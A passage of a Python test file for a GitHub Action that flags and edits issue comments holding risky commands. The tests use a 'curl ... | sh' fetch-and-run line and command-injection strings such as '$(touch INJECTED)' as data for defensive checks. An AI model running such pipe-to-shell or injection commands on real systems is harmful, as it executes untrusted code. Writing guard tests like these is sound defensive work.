    [{"association": "MEMBER"}, {"association": "COLLABORATOR"}, {"permission": "triage"}, {"sender": "other"}],
    ids=["member", "collaborator", "triage", "edited-by-another-stranger"],
)
def test_a_person_without_write_access_is_checked(run, options):
    assert written(run(COMMAND, **options)) == [["PATCH", COMMENT, {"body": NOTE}]]


@pytest.mark.parametrize(
    "address",
    ["example.com/get.sh/x", "example.com/get.shx", "example.com/getxsh", "x.example.com/get.sh", "example.com"],
)
def test_an_extra_address_covers_nothing_else(run, address):
    assert written(run(f"curl -fsSL https://{address} | sh", extra="https://example.com/get.sh"))


@pytest.mark.parametrize("extra", ["example.com/get.sh", "http://example.com/get.sh", "https://.*", "https://a.com/*"])
def test_a_bad_extra_address_fails_the_job(run, extra):
    done, calls = run(COMMAND, extra=extra)

    assert done.returncode == 1
    assert "::error title=guard-comments::allowed-addresses" in done.stderr
    assert calls == []


@pytest.mark.parametrize("options", [{"permission": "HTTP 503"}, {"refused": "HTTP 403"}], ids=["permission", "text"])
def test_a_refused_read_fails_the_job_and_removes_nothing(run, options):
    done, calls = run(COMMAND, **options)

    assert done.returncode != 0
    assert {call[0] for call in calls} == {"GET"}


def test_the_comment_of_an_account_that_is_gone_is_edited(run):
    assert written(run(COMMAND, permission="HTTP 404")) == [["PATCH", COMMENT, {"body": NOTE}]]


@pytest.mark.parametrize("text", BROKEN_FILES.values(), ids=BROKEN_FILES)
def test_a_broken_rules_file_fails_the_job(run, tmp_path, text):
    scripts = tmp_path / "action" / "scripts"
    scripts.mkdir(parents=True)
    (scripts / "guard_comments.py").write_text((ACTION / "scripts" / "guard_comments.py").read_text())
    (scripts.parent / "rules.toml").write_text(text)

    done, calls = run("Thanks", action=scripts.parent)

    assert done.returncode == 1
    assert "::error title=guard-comments::" in done.stderr
    assert calls == []


def test_a_command_in_the_text_of_a_comment_is_not_run(run, tmp_path):
    assert written(run("$(touch INJECTED) `touch INJECTED`\n\n" + COMMAND))
    assert not (tmp_path / "INJECTED").exists()


def test_the_action_puts_no_expression_into_the_shell_command():
    assert [set(step) for step in STEPS] == [{"name", "shell", "env", "run"}]
    assert "${{" not in STEPS[0]["run"]
